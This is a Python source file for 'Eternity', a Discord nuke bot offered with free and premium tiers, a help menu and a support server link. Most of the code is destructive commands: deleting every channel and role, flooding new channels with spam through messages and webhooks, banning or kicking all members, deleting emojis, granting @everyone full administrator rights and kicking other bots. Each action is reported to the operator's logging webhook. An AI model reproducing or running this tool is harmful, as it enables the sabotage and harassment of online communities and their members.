#made by 47jsk :)
import discord
import asyncio
import colorama
import json
import random
import os
from discord.ext import commands
from discord import Permissions
from discord import Webhook
from dotenv import load_dotenv
from discord.ui import Button, View
import aiohttp  # Added for webhook sending

load_dotenv()

client = commands.Bot(command_prefix=".", intents=discord.Intents.all())
client.remove_command('help')

# Configuration
CONFIG_FILE = "config.json"
PREMIUM_FILE = "premium.json"
MAX_CHANNELS = 50
MAX_MESSAGES = 1000
message_count = 0  # Global counter for messages sent
OWNER_ID = 1354343474186686607  # Replace with your Discord user ID
active_tasks = []  # Track running tasks for .stop command
boom_active = False  # Flag to disable webhooks during .boom
SUPPORT_SERVER = "https://discord.gg/afkop"  # Replace with your support server link

# Load config file
def load_config():
    try:
        with open(CONFIG_FILE, 'r') as f:
            return json.load(f)
    except FileNotFoundError:
        print(f"\x1b[38;5;196mError: Config file {CONFIG_FILE} not found.")
        return {}
    except json.JSONDecodeError:
        print("\x1b[38;5;196mError: Invalid JSON format in config file.")
        return {}

# Load premium data
def load_premium():
    try:
        with open(PREMIUM_FILE, 'r') as f:
            return json.load(f)
    except FileNotFoundError:
        return {}
    except json.JSONDecodeError:
        print("\x1b[38;5;196mError: Invalid JSON format in premium file.")
        return {}

# Save premium data
def save_premium(data):
    try:
        with open(PREMIUM_FILE, 'w') as f:
            json.dump(data, f, indent=4)
    except Exception as e:
        print(f"\x1b[38;5;196mError saving premium data: {e}")

# Check if user is premium
def is_premium(user_id):
    premium_data = load_premium()
    return str(user_id) in premium_data and premium_data[str(user_id)].get('premium', False)

# Get custom settings for a user
def get_custom_settings(user_id):
    premium_data = load_premium()
    user_id_str = str(user_id)
    if user_id_str in premium_data:
        return {
            'custom_channels': premium_data[user_id_str].get('custom_channels', []),
            'custom_messages': premium_data[user_id_str].get('custom_messages', [])
        }
    return {'custom_channels': [], 'custom_messages': []}

# Function to send logs to webhook
async def send_webhook_log(guild, user, command, details, success=True, error=None):
    config = load_config()
    webhook_url = config.get('log_webhook_url', None)
    if not webhook_url:
        print("\x1b[38;5;196mError: Webhook URL not configured in config.json")
        return

    embed = discord.Embed(
        title=f"{command} Command Executed {'Successfully' if success else 'Failed'}",
        color=0xFF0000 if success else 0xFF0000,
        timestamp=discord.utils.utcnow()
    )
    embed.add_field(name="Executor", value=f"{user.name} ({user.id})", inline=True)
    embed.add_field(name="Server", value=f"{guild.name} ({guild.id})", inline=True)
    embed.add_field(name="Member Count", value=str(guild.member_count), inline=True)
    embed.add_field(name="Details", value=details, inline=False)
    if error:
        embed.add_field(name="Error", value=str(error), inline=False)
    embed.set_footer(text="Eternity | Nuke Logger")

    async with aiohttp.ClientSession() as session:
        webhook = Webhook.from_url(webhook_url, session=session)
        try:
            await webhook.send(embed=embed, username="Nuke Logger")
            print(f"\x1b[38;5;34mSent webhook log for {command} by {user.name} in {guild.name}")
        except Exception as e:
            print(f"\x1b[38;5;196mFailed to send webhook log: {e}")

config = load_config()
channel_names = config.get('channel_names', [])
message_spam = config.get('message_spam', [])
webhook_names = config.get('webhook_names', [])

@client.event
async def on_ready():
    await client.change_presence(activity=discord.Game(name="Made By Vampire|| .gg/afkop"))
    print(f'''
╔═╗╔═╦═══╦═╗─╔╦═══╦═══╦═══╗
╚╗╚╝╔╣╔═╗║║╚╗║╠╗╔╗║╔═╗║╔═╗║
─╚╗╔╝║8446║║╔╗╚╝║║║║║─║║╚═╝║
─╔╝╚╗║╚═╝║║╚╗║║║║║║╚═╝║╔╗╔╝
╔╝╔╗╚╣╔═╗║║─║║╠╝╚╝║╔═╗║║║╚╗
╚═╝╚═╩╝─╚╩╝─╚═╩═══╩╝─╚╩╝╚═╝
\x1b[38;5;172mLogged In As {client.user}
\x1b[38;5;172mType .help To Begin
\x1b[38;5;172mVersion: v14
\x1b[38;5;172m═══════════════════════════
''')

# Help command view with buttons
class HelpView(View):
    def __init__(self):
        super().__init__(timeout=None)

    @discord.ui.button(label="Free", style=discord.ButtonStyle.green)
    async def free_button(self, interaction: discord.Interaction, button: Button):
        embed = discord.Embed(
            title="Eternity - Free Commands",
            description="Commands available to all users:",
            color=0xFF0000
        )
        embed.add_field(
            name="Free Commands",
            value="```fix\n"
                  ".boom - Destroys Guild (creates 50 channels, sends 1000 messages)\n"
                  ".banall - Bans all members\n"
                  ".kickall - Kicks all members\n"
                  ".rolespam - Spams roles\n"
                  ".emojidel - Deletes all emojis\n"
                  ".admin - Gives everyone admin\n"
                  ".help - Shows this help menu\n"
                  "```\n**Note**: `.premium` and `.stop` are owner-only.",
            inline=False
        )
        embed.set_footer(text="Eternity | Made By Vampire")
        await interaction.response.edit_message(embed=embed, view=self)

    @discord.ui.button(label="Premium", style=discord.ButtonStyle.blurple)
    async def premium_button(self, interaction: discord.Interaction, button: Button):
        embed = discord.Embed(
            title="Eternity - Premium Commands",
            description="Commands exclusive to premium users:",
            color=0xFF0000
        )
        embed.add_field(
            name="Premium Commands",
            value="```fix\n"
                  ".setcustom <channels/messages> <value1,value2,...> - Set custom channel names or messages\n"
                  ".customban <amount> - Bans a custom number of members\n"
                  ".bypass - Kicks all bots in the server\n"
                  "```",
            inline=False
        )
        embed.set_footer(text="Eternity | Made By Vampire")
        await interaction.response.edit_message(embed=embed, view=self)

    @discord.ui.button(label="Support", style=discord.ButtonStyle.red)
    async def support_button(self, interaction: discord.Interaction, button: Button):
        await interaction.response.send_message(
            f"Join our support server: {SUPPORT_SERVER}",
            ephemeral=True
        )

@client.command()
async def help(ctx):
    await ctx.message.delete()
    embed = discord.Embed(
        title="Eternity - Help Menu",
        description="Use the buttons below to view command categories.",
        color=0xFF0000
    )
    embed.add_field(
        name="Categories",
        value="**Free**: Commands for all users\n"
              "**Premium**: Exclusive commands for premium users\n"
              "**Support**: Get help in our support server",
        inline=False
    )
    embed.set_footer(text=f"Requested By {ctx.author} | Eternity | Made By Vampire")
    view = HelpView()
    await ctx.send(embed=embed, view=view)

@client.command()
@commands.is_owner()
async def stop(ctx):
    await ctx.message.delete()
    global active_tasks
    cancelled = 0
    for task in active_tasks[:]:
        if not task.done():
            task.cancel()
            cancelled += 1
    active_tasks.clear()
    await ctx.send(f"Cancelled {cancelled} running tasks.", delete_after=5)
    print(f"\x1b[38;5;34mStopped {cancelled} tasks by {ctx.author.name}")
    # Log stop command
    details = f"Cancelled {cancelled} running tasks."
    await send_webhook_log(ctx.guild, ctx.author, ".stop", details)

@client.command()
@commands.is_owner()
async def premium(ctx, user: discord.User, action: str):
    await ctx.message.delete()
    premium_data = load_premium()
    user_id = str(user.id)
    
    if action.lower() not in ['grant', 'revoke', 'check']:
        await ctx.send("Invalid action! Use `grant`, `revoke`, or `check`.", delete_after=5)
        return
    
    if action.lower() == 'grant':
        premium_data[user_id] = premium_data.get(user_id, {})
        premium_data[user_id]['premium'] = True
        save_premium(premium_data)
        await ctx.send(f"Premium status granted to {user.mention}!", delete_after=5)
        print(f"\x1b[38;5;34mPremium granted to {user.name} ({user_id})")
        await send_webhook_log(ctx.guild, ctx.author, ".premium grant", f"Granted premium status to {user.name} ({user.id})")
    
    elif action.lower() == 'revoke':
        if user_id in premium_data:
            premium_data[user_id]['premium'] = False
            save_premium(premium_data)
            await ctx.send(f"Premium status revoked from {user.mention}.", delete_after=5)
            print(f"\x1b[38;5;34mPremium revoked from {user.name} ({user_id})")
            await send_webhook_log(ctx.guild, ctx.author, ".premium revoke", f"Revoked premium status from {user.name} ({user.id})")
        else:
            await ctx.send(f"{user.mention} does not have premium status.", delete_after=5)
            await send_webhook_log(ctx.guild, ctx.author, ".premium check", f"{user.name} ({user.id}) does not have premium status")
    
    elif action.lower() == 'check':
        status = is_premium(user_id)
        await ctx.send(f"{user.mention} {'has' if status else 'does not have'} premium status.", delete_after=5)
        print(f"\x1b[38;5;34mChecked premium status for {user.name} ({user_id}): {'Premium' if status else 'Non-Premium'}")
        await send_webhook_log(ctx.guild, ctx.author, ".premium check", f"Checked premium status for {user.name} ({user.id}): {'Premium' if status else 'Non-Premium'}")

@client.command()
async def setcustom(ctx, type: str, *, values: str):
    await ctx.message.delete()
    if not is_premium(ctx.author.id):
        await ctx.send("This command is for premium users only!", delete_after=5)
        return
    
    premium_data = load_premium()
    user_id = str(ctx.author.id)
    if user_id not in premium_data:
        premium_data[user_id] = {'premium': True, 'custom_channels': [], 'custom_messages': []}
    
    if type.lower() not in ['channels', 'messages']:
        await ctx.send("Invalid type! Use `channels` or `messages`.", delete_after=5)
        return
    
    value_list = [v.strip() for v in values.split(',') if v.strip()]
    if not value_list:
        await ctx.send("Provide at least one value, separated by commas.", delete_after=5)
        return
    
    if type.lower() == 'channels':
        if len(value_list) > MAX_CHANNELS:
            await ctx.send(f"Cannot set more than {MAX_CHANNELS} channel names.", delete_after=5)
            value_list = value_list[:MAX_CHANNELS]
        premium_data[user_id]['custom_channels'] = value_list
        await ctx.send(f"Set {len(value_list)} custom channel names for {ctx.author.mention}.", delete_after=5)
        print(f"\x1b[38;5;34m{ctx.author.name} set {len(value_list)} custom channel names")
        await send_webhook_log(ctx.guild, ctx.author, ".setcustom channels", f"Set {len(value_list)} custom channel names: {', '.join(value_list)}")
    
    elif type.lower() == 'messages':
        premium_data[user_id]['custom_messages'] = value_list
        await ctx.send(f"Set {len(value_list)} custom messages for {ctx.author.mention}.", delete_after=5)
        print(f"\x1b[38;5;34m{ctx.author.name} set {len(value_list)} custom messages")
        await send_webhook_log(ctx.guild, ctx.author, ".setcustom messages", f"Set {len(value_list)} custom messages: {', '.join(value_list)}")
    
    save_premium(premium_data)

@client.command()
async def boom(ctx):
    global message_count, active_tasks, boom_active
    message_count = 0
    boom_active = True
    await ctx.message.delete()
    
    task = asyncio.current_task()
    active_tasks.append(task)
    
    log_details = []
    
    try:
        # Change server name
        old_name = ctx.guild.name
        await ctx.guild.edit(name="Eternity X Afk")
        log_details.append(f"Changed server name from '{old_name}' to 'Eternity X Afk'")
        
        user_channels = channel_names
        user_messages = message_spam
        if is_premium(ctx.author.id):
            custom_settings = get_custom_settings(ctx.author.id)
            if custom_settings['custom_channels']:
                user_channels = custom_settings['custom_channels']
            if custom_settings['custom_messages']:
                user_messages = custom_settings['custom_messages']
        
        if not user_channels or not user_messages:
            await ctx.send("No channel names or messages configured!", delete_after=5)
            log_details.append("Failed: No channel names or messages configured")
            await send_webhook_log(ctx.guild, ctx.author, ".boom", "\n".join(log_details), success=False)
            return
        
        # Delete existing channels
        deleted_channels = 0
        delete_tasks = []
        for channel in ctx.guild.channels:
            delete_tasks.append(channel.delete())
        results = await asyncio.gather(*delete_tasks, return_exceptions=True)
        deleted_channels = sum(1 for r in results if not isinstance(r, Exception))
        log_details.append(f"Deleted {deleted_channels} channels")
        print(f"\x1b[38;5;34mDeleted {deleted_channels} channels")
        
        # Create new channels
        create_tasks = [
            ctx.guild.create_text_channel(user_channels[i % len(user_channels)])
            for i in range(MAX_CHANNELS)
        ]
        channels = await asyncio.gather(*create_tasks, return_exceptions=True)
        channels = [c for c in channels if isinstance(c, discord.TextChannel)]
        log_details.append(f"Created {len(channels)} channels")
        print(f"\x1b[38;5;34mCreated {len(channels)} channels")
        
        # Delete roles
        deleted_roles = 0
        role_tasks = []
        for role in ctx.guild.roles:
            if role != ctx.guild.default_role:  # Avoid deleting @everyone
                role_tasks.append(role.delete())
        results = await asyncio.gather(*role_tasks, return_exceptions=True)
        deleted_roles = sum(1 for r in results if not isinstance(r, Exception))
        log_details.append(f"Deleted {deleted_roles} roles")
        print(f"\x1b[38;5;34mDeleted {deleted_roles} roles")
        
        # Send messages
        messages_per_channel = MAX_MESSAGES // len(channels) if channels else 0
        message_tasks = []
        for channel in channels:
            for _ in range(messages_per_channel):
                message_tasks.append(channel.send(random.choice(user_messages)))
        
        results = await asyncio.gather(*message_tasks, return_exceptions=True)
        message_count = sum(1 for r in results if not isinstance(r, Exception))
        log_details.append(f"Sent {message_count} messages across {len(channels)} channels")
        print(f"\x1b[38;5;34mSent {message_count} messages across {len(channels)} channels")
        
        # Ban members
        banned = 0
        ban_tasks = []
        for member in ctx.guild.members:
            if member.id != client.user.id:
                ban_tasks.append(ctx.guild.ban(member, reason="ED Nuke Bot"))
        results = await asyncio.gather(*ban_tasks, return_exceptions=True)
        banned = sum(1 for r in results if not isinstance(r, Exception))
        log_details.append(f"Banned {banned} members")
        print(f"\x1b[38;5;34mAttempted to ban {banned} members")
        
        await send_webhook_log(ctx.guild, ctx.author, ".boom", "\n".join(log_details))
    
    except Exception as e:
        log_details.append(f"Error occurred: {str(e)}")
        await send_webhook_log(ctx.guild, ctx.author, ".boom", "\n".join(log_details), success=False, error=str(e))
        print(f"\x1b[38;5;196mError in boom: {e}")
    finally:
        boom_active = False
        if task in active_tasks:
            active_tasks.remove(task)

@client.command()
async def customban(ctx, amount: int):
    await ctx.message.delete()
    if not is_premium(ctx.author.id):
        await ctx.send("This command is for premium users only!", delete_after=5)
        return
    
    task = asyncio.current_task()
    active_tasks.append(task)
    
    log_details = []
    
    try:
        members = [m for m in ctx.guild.members if m.id != client.user.id]
        ban_count = min(amount, len(members))
        random.shuffle(members)
        
        banned = 0
        for member in members[:ban_count]:
            try:
                await ctx.guild.ban(member, reason="Custom ban by premium user")
                banned += 1
                log_details.append(f"Banned {member.name} ({member.id})")
                print(f"\x1b[38;5;34m{member.name} Has Been Banned In {ctx.guild.name}")
                await asyncio.sleep(0.01)
            except Exception as e:
                log_details.append(f"Failed to ban {member.name} ({member.id}): {str(e)}")
                print(f"\x1b[38;5;196mUnable To Ban {member.name} In {ctx.guild.name}: {e}")
        
        log_details.insert(0, f"Attempted to ban {ban_count} members, successfully banned {banned}")
        await ctx.send(f"Successfully banned {banned}/{ban_count} members.", delete_after=5)
        print(f"\x1b[38;5;34mCustom ban completed: {banned}/{ban_count} members banned")
        await send_webhook_log(ctx.guild, ctx.author, ".customban", "\n".join(log_details))
    
    except Exception as e:
        await send_webhook_log(ctx.guild, ctx.author, ".customban", "\n".join(log_details), success=False, error=str(e))
    finally:
        if task in active_tasks:
            active_tasks.remove(task)

@client.command()
async def bypass(ctx):
    await ctx.message.delete()
    if not is_premium(ctx.author.id):
        await ctx.send("This command is for premium users only!", delete_after=5)
        return
    
    task = asyncio.current_task()
    active_tasks.append(task)
    
    log_details = []
    
    try:
        bots = [m for m in ctx.guild.members if m.bot and m.id != client.user.id]
        total_bots = len(bots)
        
        if total_bots == 0:
            await ctx.send("No bots found in the server (excluding myself).", delete_after=5)
            log_details.append("No bots found in the server (excluding bot itself)")
            await send_webhook_log(ctx.guild, ctx.author, ".bypass", "\n".join(log_details))
            return
        
        kicked = 0
        for bot in bots:
            try:
                await bot.kick(reason="Bypass command: Kicking all bots")
                kicked += 1
                log_details.append(f"Kicked bot {bot.name} ({bot.id})")
                print(f"\x1b[38;5;34m{bot.name} Has Been Kicked In {ctx.guild.name}")
                await asyncio.sleep(0.01)
            except Exception as e:
                log_details.append(f"Failed to kick {bot.name} ({bot.id}): {str(e)}")
                print(f"\x1b[38;5;196mUnable To Kick {bot.name} In {ctx.guild.name}: {e}")
        
        log_details.insert(0, f"Kicked {kicked}/{total_bots} bots")
        await ctx.send(f"Successfully kicked {kicked}/{total_bots} bots.", delete_after=5)
        print(f"\x1b[38;5;34mBypass command completed: {kicked}/{total_bots} bots kicked")
        await send_webhook_log(ctx.guild, ctx.author, ".bypass", "\n".join(log_details))
    
    except Exception as e:
        await send_webhook_log(ctx.guild, ctx.author, ".bypass", "\n".join(log_details), success=False, error=str(e))
    finally:
        if task in active_tasks:
            active_tasks.remove(task)

@client.event
async def on_guild_channel_create(channel):
    global message_count
    if boom_active:
        return
    
    task = asyncio.current_task()
    active_tasks.append(task)
    
    log_details = []
    
    try:
        webhook = await channel.create_webhook(name=random.choice(webhook_names))
        log_details.append(f"Created webhook in channel {channel.name} ({channel.id})")
        while message_count < MAX_MESSAGES:
            try:
                await channel.send(random.choice(message_spam))
                await webhook.send(content=random.choice(message_spam), username=random.choice(webhook_names))
                message_count += 2
                log_details.append(f"Sent message {message_count} in {channel.name}")
                print(f"\x1b[38;5;34m{channel.name} Has Been Pinged! [Message {message_count}]")
                await asyncio.sleep(0.01)
            except Exception as e:
                log_details.append(f"Failed to send message in {channel.name}: {str(e)}")
                print(f"\x1b[38;5;196mUnable To Ping {channel.name}: {e}")
                break
        await send_webhook_log(channel.guild, channel.guild.me, "on_guild_channel_create", "\n".join(log_details))
    except Exception as e:
        log_details.append(f"Failed to create webhook in {channel.name}: {str(e)}")
        print(f"\x1b[38;5;196mUnable To Create Webhook in {channel.name}: {e}")
        await send_webhook_log(channel.guild, channel.guild.me, "on_guild_channel_create", "\n".join(log_details), success=False, error=str(e))
    finally:
        if task in active_tasks:
            active_tasks.remove(task)

@client.command()
async def banall(ctx):
    await ctx.message.delete()
    task = asyncio.current_task()
    active_tasks.append(task)
    
    log_details = []
    
    try:
        banned = 0
        for member in list(ctx.guild.members):
            if member.id != client.user.id:
                try:
                    await ctx.guild.ban(member, reason="ED Nuke Bot")
                    banned += 1
                    log_details.append(f"Banned {member.name} ({member.id})")
                    print(f"\x1b[38;5;34m{member.name} Has Been Banned In {ctx.guild.name}")
                    await asyncio.sleep(0.01)
                except Exception as e:
                    log_details.append(f"Failed to ban {member.name} ({member.id}): {str(e)}")
                    print(f"\x1b[38;5;196mUnable To Ban {member.name} In {ctx.guild.name}: {e}")
        log_details.insert(0, f"Banned {banned} members")
        await send_webhook_log(ctx.guild, ctx.author, ".banall", "\n".join(log_details))
    except Exception as e:
        await send_webhook_log(ctx.guild, ctx.author, ".banall", "\n".join(log_details), success=False, error=str(e))
    finally:
        if task in active_tasks:
            active_tasks.remove(task)

@client.command()
async def kickall(ctx):
    await ctx.message.delete()
    task = asyncio.current_task()
    active_tasks.append(task)
    
    log_details = []
    
    try:
        kicked = 0
        for member in list(ctx.guild.members):
            try:
                await member.kick(reason="ED Nuke Bot")
                kicked += 1
                log_details.append(f"Kicked {member.name} ({member.id})")
                print(f"\x1b[38;5;34m{member.name} Has Been Kicked In {ctx.guild.name}")
                await asyncio.sleep(0.01)
            except Exception as e:
                log_details.append(f"Failed to kick {member.name} ({member.id}): {str(e)}")
                print(f"\x1b[38;5;196mUnable To Kick {member.name} In {ctx.guild.name}: {e}")
        log_details.insert(0, f"Kicked {kicked} members")
        await send_webhook_log(ctx.guild, ctx.author, ".kickall", "\n".join(log_details))
    except Exception as e:
        await send_webhook_log(ctx.guild, ctx.author, ".kickall", "\n".join(log_details), success=False, error=str(e))
    finally:
        if task in active_tasks:
            active_tasks.remove(task)

@client.command()
async def rolespam(ctx):
    await ctx.message.delete()
    task = asyncio.current_task()
    active_tasks.append(task)
    
    log_details = []
    
    try:
        created_roles = 0
        for i in range(250):
            try:
                await ctx.guild.create_role(name=f"TRASHED BY ETERNITY")
                created_roles += 1
                log_details.append(f"Created role 'TRASHED BY ETERNITY' ({i+1})")
                print(f"\x1b[38;5;34mSuccessfully Created Role In {ctx.guild.name}!")
                await asyncio.sleep(0.01)
            except Exception as e:
                log_details.append(f"Failed to create role {i+1}: {str(e)}")
                print(f"\x1b[38;5;196mUnable To Create Roles In {ctx.guild.name}: {e}")
        log_details.insert(0, f"Created {created_roles} roles")
        await send_webhook_log(ctx.guild, ctx.author, ".rolespam", "\n".join(log_details))
    except Exception as e:
        await send_webhook_log(ctx.guild, ctx.author, ".rolespam", "\n".join(log_details), success=False, error=str(e))
    finally:
        if task in active_tasks:
            active_tasks.remove(task)

@client.command()
async def emojidel(ctx):
    await ctx.message.delete()
    task = asyncio.current_task()
    active_tasks.append(task)
    
    log_details = []
    
    try:
        deleted_emojis = 0
        for emoji in list(ctx.guild.emojis):
            try:
                await emoji.delete()
                deleted_emojis += 1
                log_details.append(f"Deleted emoji {emoji.name}")
                print(f"\x1b[38;5;34mSuccessfully Deleted Emoji {emoji.name} In {ctx.guild.name}!")
                await asyncio.sleep(0.01)
            except Exception as e:
                log_details.append(f"Failed to delete emoji {emoji.name}: {str(e)}")
                print(f"\x1b[38;5;196mUnable To Delete Emoji {emoji.name} In {ctx.guild.name}: {e}")
        log_details.insert(0, f"Deleted {deleted_emojis} emojis")
        await send_webhook_log(ctx.guild, ctx.author, ".emojidel", "\n".join(log_details))
    except Exception as e:
        await send_webhook_log(ctx.guild, ctx.author, ".emojidel", "\n".join(log_details), success=False, error=str(e))
    finally:
        if task in active_tasks:
            active_tasks.remove(task)

@client.command()
async def admin(ctx):
    await ctx.message.delete()
    task = asyncio.current_task()
    active_tasks.append(task)
    
    log_details = []
    
    try:
        for role in list(ctx.guild.roles):
            if role.name == '@everyone':
                try:
                    await role.edit(permissions=Permissions.all())
                    log_details.append("Gave @everyone admin permissions")
                    print(f"\x1b[38;5;34mGave @everyone Admin In {ctx.guild.name}!")
                    await asyncio.sleep(0.01)
                except Exception as e:
                    log_details.append(f"Failed to give @everyone admin: {str(e)}")
                    print(f"\x1b[38;5;196mUnable To Give @everyone Admin In {ctx.guild.name}: {e}")
        await send_webhook_log(ctx.guild, ctx.author, ".admin", "\n".join(log_details))
    except Exception as e:
        await send_webhook_log(ctx.guild, ctx.author, ".admin", "\n".join(log_details), success=False, error=str(e))
    finally:
        if task in active_tasks:
            active_tasks.remove(task)

# Set bot owner
client.owner_id = OWNER_ID

client.run("Tokenhere")  # Replace with your bot token